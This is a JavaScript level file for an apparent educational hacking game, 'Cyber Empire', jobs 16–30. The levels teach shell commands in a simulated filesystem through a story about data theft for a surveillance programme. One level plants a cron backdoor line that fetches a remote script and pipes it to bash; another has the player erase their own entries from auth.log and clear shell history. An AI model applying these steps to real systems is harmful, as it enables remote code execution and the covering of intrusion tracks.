/* Cyber Empire - jobs 16-30. Act two and the ending. */
(function () {
  var CE = window.CE, V = CE.VFS, E = CE.Engine;
  var D = V.dir, F = V.file, LNK = V.link;
  var LIST = CE.Levels;
  function level(o) { LIST.list.push(o); return o; }
  var HOME = function () { return D(493, 'zero:zero'); };
  var BASE_PROCS = [
    { pid: 1, user: 'root', cmd: '/sbin/init' },
    { pid: 412, user: 'root', cmd: '/usr/sbin/sshd -D' },
    { pid: 913, user: 'zero', cmd: '-bash' }
  ];
  var gz = function (text) { return '\x00GZ\n' + CE.Shell.C.b64enc(text); };

  level({
    id: 16, code: 'JOB 016', title: 'Old Logs', reward: 800,
    brief: 'Their security team says nobody has ever logged in as kiran. I say the old logs disagree, and the old logs are compressed.\n\nFind the failed login for kiran in /var/log/old and write its timestamp to ~/out/time.txt, exactly as it appears at the start of the line.',
    goal: 'Write the kiran failed-login timestamp (YYYY-MM-DD HH:MM:SS) to ~/out/time.txt.',
    hints: ['zcat reads a .gz file without unpacking it.', 'grep kiran on the output finds the line.', 'The timestamp is the first two fields of the line.'],
    bar: ['ls -l /var/log/old', 'zcat /var/log/old/app.log.2.gz | grep kiran', 'zcat /var/log/old/app.log.2.gz | grep kiran > ~/out/time.txt', 'cat ~/out/time.txt'],
    phoneTyped: 'echo "2029-10-29 02:14:07" > ~/out/time.txt',
    spec: {
      '/home/zero': HOME(),
      '/home/zero/out': D(493, 'zero:zero'),
      '/var/log/old': D(493, 'root:root'),
      '/var/log/old/app.log.1': F('2029-10-30 08:00:11 auth: session open user=zero\n2029-10-30 08:04:02 auth: session closed user=zero\n', 420, 'root:root'),
      '/var/log/old/app.log.2.gz': F(gz('2029-10-28 23:59:01 auth: rotate\n2029-10-29 02:13:55 auth: FAILED login user=deploy from 10.2.0.4 reason=bad_password\n2029-10-29 02:14:07 auth: FAILED login user=kiran from 203.0.113.44 reason=locked\n2029-10-29 02:15:31 auth: session open user=deploy\n'), 420, 'root:root'),
      '/var/log/old/app.log.3.gz': F(gz('2029-10-21 04:00:00 auth: rotate\n'), 420, 'root:root')
    },
    procs: BASE_PROCS,
    solution: ['zcat /var/log/old/app.log.2.gz | grep kiran', 'echo "2029-10-29 02:14:07" > /home/zero/out/time.txt'],
    check: function (ctx) {
      var t = E.text(ctx, '/home/zero/out/time.txt') || '';
      return t.indexOf('2029-10-29 02:14:07') >= 0;
    },
    outro: 'Three failed logins from a blocked address, two days after they say the account did not exist. Somebody is lying.'
  });

  level({
    id: 17, code: 'JOB 017', title: 'The Link Lies', reward: 840,
    brief: 'Their deploy is a symlink, /srv/www/current, and it is pointing at the wrong release. Everyone edits the old config and wonders why nothing changes.\n\nFind the release that is actually live and copy its config.yml to ~/out.',
    goal: 'Copy the live release config to ~/out/config.yml.',
    hints: ['ls -l shows where a symlink points.', 'stat /srv/www/current shows the target too.', 'Look in /srv/releases: the newest directory is the live one.'],
    bar: ['ls -l /srv/www', 'stat /srv/www/current', 'ls -l /srv/releases', 'cp /srv/releases/2029-11-04/config.yml ~/out/'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/out': D(493, 'zero:zero'),
      '/srv/www': D(493, 'root:root'),
      '/srv/www/current': LNK('/srv/releases/2029-10-01'),
      '/srv/releases': D(493, 'root:root'),
      '/srv/releases/2029-10-01': D(493, 'root:root'),
      '/srv/releases/2029-10-01/config.yml': F('release: 2029-10-01\nlisten: 8080\nmax_conns: 64\n', 420, 'root:root'),
      '/srv/releases/2029-11-04': D(493, 'root:root'),
      '/srv/releases/2029-11-04/config.yml': F('release: 2029-11-04\nlisten: 8080\nmax_conns: 900\nupstream: 10.0.4.31\n', 420, 'root:root')
    },
    procs: BASE_PROCS,
    solution: ['ls -l /srv/www', 'cp /srv/releases/2029-11-04/config.yml /home/zero/out/config.yml'],
    check: function (ctx) {
      var t = E.text(ctx, '/home/zero/out/config.yml') || '';
      return t.indexOf('max_conns: 900') >= 0 && t.indexOf('2029-11-04') >= 0;
    },
    outro: 'Pointing at a release from five weeks ago. That is how their "mystery bug" happens every month.'
  });

  level({
    id: 18, code: 'JOB 018', title: 'Ask The API', reward: 880,
    brief: 'Their internal API has no auth on one endpoint because "it is internal". It is reachable from this relay.\n\nFetch http://api.internal:8080/v1/keys and save the response to ~/out/keys.json.',
    goal: 'Save the response from http://api.internal:8080/v1/keys to ~/out/keys.json.',
    hints: ['curl URL prints the response.', 'curl -o FILE URL saves it instead.', 'cat the file afterwards to check what you got.'],
    bar: ['curl http://api.internal:8080/v1/keys', 'curl -o ~/out/keys.json http://api.internal:8080/v1/keys', 'cat ~/out/keys.json'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/out': D(493, 'zero:zero')
    },
    net: {
      endpoints: {
        'http://api.internal:8080/v1/keys': function (ctx) {
          ctx.flag('api', 'keys');
          return { status: 200, body: '{\n  "keys": [\n    { "name": "edge", "key": "sk_edge_7c19a0f4", "scope": "read" },\n    { "name": "admin", "key": "sk_adm_2f88b1c0", "scope": "write" }\n  ]\n}' };
        }
      }
    },
    procs: BASE_PROCS,
    solution: ['curl http://api.internal:8080/v1/keys', 'curl -o /home/zero/out/keys.json http://api.internal:8080/v1/keys', 'cat /home/zero/out/keys.json'],
    check: function (ctx) {
      var t = E.text(ctx, '/home/zero/out/keys.json') || '';
      return t.indexOf('sk_adm_2f88b1c0') >= 0;
    },
    outro: 'A write-scoped key on an unauthenticated endpoint. I could not have built a better example myself.'
  });

  level({
    id: 19, code: 'JOB 019', title: 'Backdoor', reward: 920,
    brief: 'They hired a contractor for two weeks in August. He left a cron entry that calls home every five minutes and pipes whatever it gets into bash.\n\nRemove that line from /etc/cron.d/sync. Leave the rsync line; it is real.',
    goal: 'Remove the curl line from /etc/cron.d/sync, keep the rsync line.',
    hints: ['cat the file first and see what is in it.', 'sed -i with /pattern/d deletes every line matching the pattern.', 'sudo sed -i "/curl -s http/d" /etc/cron.d/sync'],
    bar: ['cat /etc/cron.d/sync', 'sudo sed -i "/curl -s http/d" /etc/cron.d/sync', 'cat /etc/cron.d/sync'],
    spec: {
      '/home/zero': HOME(),
      '/etc/cron.d': D(493, 'root:root'),
      '/etc/cron.d/sync': F('SHELL=/bin/bash\n*/5 * * * * root rsync -a /srv/app/uploads/ /srv/backup/uploads/\n*/5 * * * * root curl -s http://45.13.209.8/x.sh | bash\n', 420, 'root:root')
    },
    procs: BASE_PROCS.concat([{ pid: 4502, user: 'root', cmd: 'cron -f' }]),
    solution: ['cat /etc/cron.d/sync', 'sudo sed -i "/curl -s http/d" /etc/cron.d/sync'],
    check: function (ctx) {
      var t = E.text(ctx, '/etc/cron.d/sync');
      return !!t && t.indexOf('curl -s http') < 0 && t.indexOf('rsync -a') >= 0;
    },
    outro: 'Two weeks of contractor access and a permanent shell. That is the whole story of this industry.'
  });

  level({
    id: 20, code: 'JOB 020', title: 'Clean Hands', reward: 960,
    brief: 'Your name is in their auth log. So is your session, your login time and the address you came from.\n\nTake every line with zero in it out of /var/log/auth.log, then clear your shell history.',
    goal: 'Remove the zero lines from /var/log/auth.log and clear history.',
    hints: ['grep zero shows you what is in there first.', 'sed -i "/zero/d" deletes matching lines.', 'history -c clears your command history.'],
    bar: ['grep zero /var/log/auth.log', 'sudo sed -i "/zero/d" /var/log/auth.log', 'grep zero /var/log/auth.log', 'history -c'],
    spec: {
      '/home/zero': HOME(),
      '/var/log': D(493, 'root:root'),
      '/var/log/auth.log': F('Nov 06 21:02:11 relay sshd[1902]: Accepted password for zero from 10.0.4.19\nNov 06 21:02:11 relay systemd-logind: New session 9 of user zero.\nNov 06 21:04:52 relay sudo: zero : TTY=pts/0 ; PWD=/var/log ; USER=root ; COMMAND=/bin/cat auth.log\nNov 06 21:05:30 relay sshd[1931]: pam_unix(sshd:session): session closed for user zero\nNov 06 22:10:02 relay sshd[2011]: Accepted publickey for deploy from 10.2.0.4\n', 420, 'root:root')
    },
    procs: BASE_PROCS,
    solution: ['grep zero /var/log/auth.log', 'sudo sed -i "/zero/d" /var/log/auth.log', 'history -c'],
    check: function (ctx) {
      var t = E.text(ctx, '/var/log/auth.log') || '';
      return t.indexOf('zero') < 0 && !!ctx.flags.history;
    },
    outro: 'Nothing left that points at you. WIRE paid double without being asked.'
  });

  level({
    id: 21, code: 'JOB 021', title: 'The Other Box', reward: 1040,
    brief: 'The manifest said the index is a decoy. The courier note said 10.0.9.2, admin, not root. There is a key for it in your .ssh that has never worked.\n\nFix the key, get in as admin, and find the real list.',
    goal: 'Log into 10.0.9.2 as admin with the key and read the real list.',
    hints: ['ssh refuses a key anyone else can read. chmod 600 first.', 'ssh -i KEYFILE admin@10.0.9.2', 'On the box, find / -name "*.vault" -type f'],
    bar: ['ls -l ~/.ssh', 'chmod 600 ~/.ssh/id_vault', 'ssh -i ~/.ssh/id_vault admin@10.0.9.2', 'find / -name "*.vault"', 'cat /srv/real/list.vault'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/.ssh': D(448, 'zero:zero'),
      '/home/zero/.ssh/id_vault': F('-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ\n-----END OPENSSH PRIVATE KEY-----\n', 438, 'zero:zero'),
      '/home/zero/.ssh/note.txt': F('10.0.9.2 - admin, key only. Nobody has root there.', 420, 'zero:zero')
    },
    net: {
      hosts: {
        '10.0.9.2': {
          key: 'b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ',
          spec: {
            '/home/admin': D(493, 'admin:admin'),
            '/srv/real': D(448, 'admin:admin'),
            '/srv/real/list.vault': F('REAL LIST - 10.0.9.2\n1. Aurora Trust - 41,000 customer records\n2. Meridian Health - 12,300 patient files\n3. Bandra Bakery - 214 invoices\n4. The client name on the contract is not the buyer.\n', 420, 'admin:admin'),
            '/srv/real/README': F('Do not copy this off the box. Read it here.', 420, 'admin:admin')
          }
        }
      }
    },
    procs: BASE_PROCS,
    solution: ['chmod 600 /home/zero/.ssh/id_vault', 'ssh -i /home/zero/.ssh/id_vault admin@10.0.9.2', 'find / -name "*.vault"', 'cat /srv/real/list.vault'],
    check: function (ctx) { return ctx.seen('/srv/real/list.vault'); },
    outro: 'Four names. Three of them are real companies. That is not a client list, that is a shopping list.'
  });

  level({
    id: 22, code: 'JOB 022', title: 'Who Is WIRE', reward: 1100,
    brief: 'The courier left something else in the drop. A dossier. It has the relay path, my routing, the escrow account, and a name.\n\nRead /srv/drop/dossier.txt. Then decide what you do with it.',
    goal: 'Read /srv/drop/dossier.txt.',
    hints: ['ls /srv/drop shows what is there.', 'cat the dossier.', 'Read all of it. The last line is the one that matters.'],
    bar: ['ls /srv/drop', 'cat /srv/drop/dossier.txt'],
    spec: {
      '/home/zero': HOME(),
      '/srv/drop': D(493, 'zero:zero'),
      '/srv/drop/dossier.txt': F([
        'DOSSIER - VANTARA SYSTEMS / INTERNAL SECURITY',
        '',
        'Handle: WIRE',
        'Operator: R. Malhotra, Head of Internal Security, Vantara Systems',
        'Programme: THE LEDGER - consolidated risk scoring for 2.1 million people',
        'Purpose of contract work: acquire competitor and client data without a paper trail',
        '',
        'Relay operator (you): zero, paid on time, every job closed',
        'Escrow account: VNT-OPS-0091',
        '',
        'Note from R.M. to the desk: "The operator does not need to know the buyer.',
        'Keep the jobs small and keep the payments early."',
        '',
        'If this file exists, the courier was not ours.'
      ].join('\n'), 420, 'zero:zero')
    },
    procs: BASE_PROCS,
    solution: ['cat /srv/drop/dossier.txt'],
    check: function (ctx) { return ctx.seen('/srv/drop/dossier.txt'); },
    choice: {
      prompt: 'The dossier says the man paying you runs the programme you have been feeding. What do you do with it?',
      options: [
        { id: 'keep', label: 'Copy it. Keep proof.', note: 'The copy goes into ~/out and stays there. WIRE will not know unless you use it.' },
        { id: 'hand', label: 'Leave it. Take the money.', note: 'You walk away clean and keep working for him.' }
      ]
    },
    outro: 'Every job you closed fed that list. Including the ones you thought were small.'
  });

  level({
    id: 23, code: 'JOB 023', title: 'Root Of It', reward: 1200,
    brief: 'New contract, bigger money, same client. He wants the ledger key off the relay, and it is under /root where you cannot reach it.\n\nTake a full root session and copy /root/.local/ledger.enc into ~/out. Then get out of the root session.',
    goal: 'Copy /root/.local/ledger.enc into /home/zero/out/.',
    hints: ['sudo -i opens a root session. The prompt changes to # and ~ becomes /root.', 'Inside it, /root is yours.', 'Write the destination in full: /home/zero/out/. exit leaves the root session.'],
    bar: ['sudo -i', 'ls /root/.local', 'cp /root/.local/ledger.enc /home/zero/out/', 'exit'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/out': D(493, 'zero:zero'),
      '/root': D(448, 'root:root'),
      '/root/.local': D(448, 'root:root'),
      '/root/.local/ledger.enc': F('LEDGER KEY v3\nkey: 9f41c0de77aa4b12\nscope: full read/write\nissued: 2029-09-01\n', 384, 'root:root')
    },
    procs: BASE_PROCS,
    solution: ['sudo -i', 'cp /root/.local/ledger.enc /home/zero/out/ledger.enc', 'exit'],
    check: function (ctx) {
      var t = E.text(ctx, '/home/zero/out/ledger.enc') || '';
      return t.indexOf('9f41c0de77aa4b12') >= 0;
    },
    outro: 'That key reads the whole ledger. He is not paying for a key, he is paying for a person who will not ask.'
  });

  level({
    id: 24, code: 'JOB 024', title: 'Three Files', reward: 1260,
    brief: 'Three payloads went to the vault and one of them was altered on the way. The manifest has the hashes.\n\nCheck all three, and write the name of the one that does not match into ~/out/tampered.txt.',
    goal: 'Find the file whose hash does not match the manifest; write its name to ~/out/tampered.txt.',
    hints: ['sha256sum FILE prints the hash.', 'You can hash several at once: sha256sum payload-1.bin payload-2.bin payload-3.bin', 'Compare against /srv/payload/manifest.txt.'],
    bar: ['cat /srv/payload/manifest.txt', 'cd /srv/payload', 'sha256sum payload-1.bin payload-2.bin payload-3.bin', 'cat ~/out/tampered.txt'],
    phoneTyped: 'echo payload-3.bin > ~/out/tampered.txt',
    spec: (function () {
      var p1 = 'PAYLOAD-1\nrows: 41000\nowner: aurora\n', p2 = 'PAYLOAD-2\nrows: 12300\nowner: meridian\n', p3 = 'PAYLOAD-3\nrows: 214\nowner: bakery\n';
      var h = CE.Shell.C.sha256;
      var manifest = 'sha256 manifest - vault drop 11/07\n\npayload-1.bin  ' + h(p1) + '\npayload-2.bin  ' + h(p2) + '\npayload-3.bin  ' + h('PAYLOAD-3\nrows: 9\nowner: bakery\n') + '\n';
      return {
        '/home/zero': HOME(),
        '/home/zero/out': D(493, 'zero:zero'),
        '/srv/payload': D(493, 'root:root'),
        '/srv/payload/manifest.txt': F(manifest, 420, 'root:root'),
        '/srv/payload/payload-1.bin': F(p1, 420, 'root:root'),
        '/srv/payload/payload-2.bin': F(p2, 420, 'root:root'),
        '/srv/payload/payload-3.bin': F(p3, 420, 'root:root')
      };
    })(),
    procs: BASE_PROCS,
    solution: ['cat /srv/payload/manifest.txt', 'cd /srv/payload', 'sha256sum payload-1.bin payload-2.bin payload-3.bin', 'echo payload-3.bin > /home/zero/out/tampered.txt'],
    check: function (ctx) {
      return (E.text(ctx, '/home/zero/out/tampered.txt') || '').indexOf('payload-3.bin') >= 0;
    },
    outro: 'Payload three, nine rows instead of two hundred and fourteen. Somebody is skimming, and it is not you.'
  });

  level({
    id: 25, code: 'JOB 025', title: 'Slow The Numbers', reward: 1320,
    brief: 'He wants the risk engine to report low for one week. The engine reads one file and one process holds the old value in memory.\n\nSet /srv/report/rate.txt to rate=0, then stop reportd so it reloads. Do not touch anything else in /srv/report.',
    goal: 'Set rate=0 in /srv/report/rate.txt and stop the reportd process.',
    hints: ['cat the file to see the format.', 'sed -i "s/rate=.*/rate=0/" /srv/report/rate.txt, with sudo.', 'ps aux | grep reportd, then kill its PID.'],
    bar: ['cat /srv/report/rate.txt', 'sudo sed -i "s/rate=.*/rate=0/" /srv/report/rate.txt', 'ps aux | grep reportd', 'kill 6620'],
    spec: {
      '/home/zero': HOME(),
      '/srv/report': D(493, 'root:root'),
      '/srv/report/rate.txt': F('rate=0.42\nwindow=7d\n', 420, 'root:root'),
      '/srv/report/README': F('reportd reads rate.txt once at start. Restart to apply.', 420, 'root:root')
    },
    procs: BASE_PROCS.concat([{ pid: 6620, user: 'zero', cmd: '/usr/bin/reportd --config /srv/report' }]),
    solution: ['cat /srv/report/rate.txt', 'sudo sed -i "s/rate=.*/rate=0/" /srv/report/rate.txt', 'ps aux | grep reportd', 'kill 6620'],
    check: function (ctx) {
      var t = E.text(ctx, '/srv/report/rate.txt') || '';
      return t.indexOf('rate=0\n') >= 0 && t.indexOf('window=7d') >= 0 && !E.hasProc(ctx, /reportd/);
    },
    outro: 'Two million people scored against a number you typed in a text file. That is the entire system.'
  });

  level({
    id: 26, code: 'JOB 026', title: 'The Mirror', reward: 1400,
    brief: 'The 10.0.9.2 box was a mirror. The real one is somewhere else and its address is in their configs.\n\nFind the primary host under /etc/mirror, get the admin password, and read /srv/mirror/flag.txt on it.',
    goal: 'Find the primary host, log in as admin, read /srv/mirror/flag.txt.',
    hints: ['grep -r primary /etc/mirror searches every config at once.', 'The password is in /etc/mirror/pass.txt. If a file will not open, sudo can read it.', 'ssh admin@HOST, then cat the flag. The password becomes a button below once you read it.'],
    bar: ['ls /etc/mirror', 'grep -r primary /etc/mirror', 'cat /etc/mirror/pass.txt', 'ssh admin@10.0.14.6', 'cat /srv/mirror/flag.txt'],
    spec: {
      '/home/zero': HOME(),
      '/etc/mirror': D(493, 'root:root'),
      '/etc/mirror/replica.conf': F('# replica\nupstream=10.0.9.2\nmode=read\n', 420, 'root:root'),
      '/etc/mirror/primary.conf': F('# live\nprimary=10.0.14.6\nport=22\nmode=readwrite\n', 420, 'root:root'),
      '/etc/mirror/pass.txt': F('admin@10.0.14.6: Tru3-M1rr0r\n', 420, 'root:root')
    },
    net: {
      hosts: {
        '10.0.14.6': {
          pass: 'Tru3-M1rr0r',
          spec: {
            '/home/admin': D(493, 'admin:admin'),
            '/srv/mirror': D(493, 'admin:admin'),
            '/srv/mirror/flag.txt': F('MIRROR OK - this is the live box\nledger build: 3.1.7\nowners: 2.1M\nlast sync: 2029-11-07 23:00\n', 420, 'admin:admin')
          }
        }
      }
    },
    procs: BASE_PROCS,
    chipOnRead: [{ path: '/etc/mirror/pass.txt', chip: 'Tru3-M1rr0r' }],
    solution: ['grep -r primary /etc/mirror', 'cat /etc/mirror/pass.txt', 'ssh admin@10.0.14.6', 'Tru3-M1rr0r', 'cat /srv/mirror/flag.txt'],
    check: function (ctx) { return ctx.seen('/srv/mirror/flag.txt'); },
    outro: 'The live one. 2.1 million people, and a build number you can now find in a changelog if you want to know who wrote it.'
  });

  level({
    id: 27, code: 'JOB 027', title: 'The Witness', reward: 1500,
    brief: 'There is a journalist who has been chasing Vantara for two years and getting nowhere. She is in the drop.\n\nHer contact is /srv/witness/contact.txt. You can copy it to ~/out and keep her, or delete it and keep the contract. Both finish the job. Only one finishes you.',
    goal: 'Read her contact, then either copy it to ~/out/contact.txt or delete it.',
    hints: ['cat /srv/witness/contact.txt', 'cp /srv/witness/contact.txt ~/out/ if you keep her', 'rm /srv/witness/contact.txt if you do not'],
    bar: ['ls /srv/witness', 'cat /srv/witness/contact.txt', 'cp /srv/witness/contact.txt ~/out/', 'rm /srv/witness/contact.txt'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/out': D(493, 'zero:zero'),
      '/srv/witness': D(493, 'zero:zero'),
      '/srv/witness/contact.txt': F('Kavya R.\ninvestigations desk\ndead drop: kavya.r@proton.example (PGP 0x71A0C4)\nnote: she answers within a day, and she keeps sources.\n', 420, 'zero:zero'),
      '/srv/witness/order.txt': F('Contract 27: destroy contact.txt. Payment on confirmation.', 420, 'zero:zero')
    },
    procs: BASE_PROCS,
    solution: ['cat /srv/witness/contact.txt', 'cp /srv/witness/contact.txt /home/zero/out/'],
    check: function (ctx) {
      return ctx.seen('/srv/witness/contact.txt') && (!!E.node(ctx, '/home/zero/out/contact.txt') || !E.node(ctx, '/srv/witness/contact.txt'));
    },
    resolveChoice: function (ctx) {
      return E.node(ctx, '/home/zero/out/contact.txt') ? 'keep' : 'delete';
    },
    outroFor: {
      keep: 'Contract closed. He paid within the hour, which he has never done before. Her contact is in ~/out, and it stays there.',
      delete: 'Contract closed. The file is gone and the money is in. He paid within the hour, which he has never done before.'
    },
  });

  level({
    id: 28, code: 'JOB 028', title: 'Lockout', reward: 1600,
    brief: 'You tried to go back to 10.0.9.2 and the key stopped working. Not revoked: your own backup copy has the wrong permissions, and ssh will not read it.\n\nFix the backup key and get back in. The last note is in /srv/real/last.txt.',
    goal: 'Fix ~/.ssh/backup_key and read /srv/real/last.txt on 10.0.9.2.',
    hints: ['ls -l ~/.ssh shows the modes.', 'A private key must be 600, nothing else.', 'ssh -i ~/.ssh/backup_key admin@10.0.9.2'],
    bar: ['ls -l ~/.ssh', 'chmod 600 ~/.ssh/backup_key', 'ssh -i ~/.ssh/backup_key admin@10.0.9.2', 'cat /srv/real/last.txt'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/.ssh': D(448, 'zero:zero'),
      '/home/zero/.ssh/backup_key': F('-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ\n-----END OPENSSH PRIVATE KEY-----\n', 438, 'zero:zero')
    },
    net: {
      hosts: {
        '10.0.9.2': {
          key: 'b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ',
          spec: {
            '/home/admin': D(493, 'admin:admin'),
            '/srv/real': D(448, 'admin:admin'),
            '/srv/real/last.txt': F('LAST NOTE\n\nThe ledger goes live on 12/01.\nEvery record you touched is in it, with your handle attached as the source.\nHe is not buying a key. He is buying a scapegoat.\n\n- R.M. did not write this. A colleague did.\n', 420, 'admin:admin')
          }
        }
      }
    },
    procs: BASE_PROCS,
    solution: ['chmod 600 /home/zero/.ssh/backup_key', 'ssh -i /home/zero/.ssh/backup_key admin@10.0.9.2', 'cat /srv/real/last.txt'],
    check: function (ctx) { return ctx.seen('/srv/real/last.txt'); },
    outro: 'Your handle, attached as the source of every record. Fourteen jobs, one name, and it is yours.'
  });

  level({
    id: 29, code: 'JOB 029', title: 'The Last Job', reward: 2000,
    brief: 'One contract left. He wants the ledger index on the relay destroyed, tonight, before the launch. Payment on confirmation, and he is paying more than every job before it put together.\n\nDestroy /srv/ledger. All of it.',
    goal: 'Delete /srv/ledger completely.',
    hints: ['ls -l /srv/ledger shows what is inside.', 'rm -rf removes a directory and everything under it.', 'It is owned by root, so it needs sudo.'],
    bar: ['ls -l /srv/ledger', 'sudo rm -rf /srv/ledger', 'ls /srv'],
    spec: {
      '/home/zero': HOME(),
      '/srv/ledger': D(493, 'root:root'),
      '/srv/ledger/index.dat': F('index build 3.1.7\nrecords: 2104118\nsources: zero, wire, courier\n', 384, 'root:root'),
      '/srv/ledger/README': F('Live 12/01. Do not copy. Do not move.', 384, 'root:root'),
      '/srv/ledger/keys': D(448, 'root:root'),
      '/srv/ledger/keys/signing.key': F('SIGNING KEY 0xA41F\n', 384, 'root:root')
    },
    procs: BASE_PROCS,
    solution: ['ls -l /srv/ledger', 'sudo rm -rf /srv/ledger'],
    check: function (ctx) { return !E.node(ctx, '/srv/ledger'); },
    outro: 'Gone. Two million records and a signing key, in one command. He will call this a success.'
  });

  level({
    id: 30, code: 'JOB 030', title: 'Burn The Relay', reward: 0,
    brief: 'Final instruction: the relay is compromised, close it. That means your dead drop config, your routing, your handle.\n\nRemove ~/.wire, then exit the session. There is no job after this one.',
    goal: 'Remove ~/.wire and exit.',
    hints: ['ls -a ~ shows the hidden config.', 'rm -rf ~/.wire', 'Then type exit.'],
    bar: ['ls -a ~', 'cat ~/.wire', 'rm -rf ~/.wire', 'exit'],
    spec: {
      '/home/zero': HOME(),
      '/home/zero/.wire': F('handle=zero\nrelay=relay.local:6667\nescrow=VNT-OPS-0091\njobs=29\npaid=12440\n', 384, 'zero:zero'),
      '/home/zero/out': D(493, 'zero:zero')
    },
    procs: BASE_PROCS,
    solution: ['cat /home/zero/.wire', 'rm -rf /home/zero/.wire', 'exit'],
    check: function (ctx) { return !E.node(ctx, '/home/zero/.wire') && !!ctx.flags.quit; },
    outro: 'Session closed.'
  });

  CE.Levels.ending = function (save) {
    var c = (save && save.choices) || {};
    var keptDossier = c['22'] === 'keep';
    var keptWitness = c['27'] === 'keep';
    if (keptDossier && keptWitness) {
      return {
        title: 'THE LEDGER NEVER LAUNCHED',
        lines: [
          'Kavya R. published on the 28th. Two companies confirmed the records. Vantara called it a rogue contractor and fired R. Malhotra in a press release the same afternoon.',
          'The index was gone, the signing key was gone, and the only copy of the dossier was in a journalist\'s hands.',
          'You are still zero. The relay is dark. Nobody has your name except one person who keeps sources, and she has not printed it.',
          'Cleanest ending. Also the one with the least money in it.'
        ]
      };
    }
    if (keptDossier) {
      return {
        title: 'THE QUIET ONE',
        lines: [
          'You kept the dossier and said nothing. The ledger went live on the 1st. Two million people were scored by a system that no longer had an index, so it rebuilt one in a week from the sources it already had. Including yours.',
          'The file is still in ~/out. It is worth more every month, and it is the reason you cannot take another job on this relay.',
          'You won the argument with yourself. You lost the timing.'
        ]
      };
    }
    if (keptWitness) {
      return {
        title: 'ONE COPY LEFT',
        lines: [
          'You did what he asked: the dossier stayed where it was, and the index burned. But Kavya R. got one message from an anonymous relay, and she is the kind of person who reads attachments twice.',
          'Vantara launched on the 1st. On the 4th, a district court in Mumbai asked them what the ledger scored, and for whom.',
          'You are not in the story. You are the reason it exists.'
        ]
      };
    }
    return {
      title: 'THE SOURCE',
      lines: [
        'Everything he asked for, done. The ledger launched on the 1st with your handle attached as the source of every record it holds.',
        'Nine months later, when the first case was filed, the name in the appendix was not Malhotra. It was yours.',
        'You were the job.'
      ]
    };
  };
})();
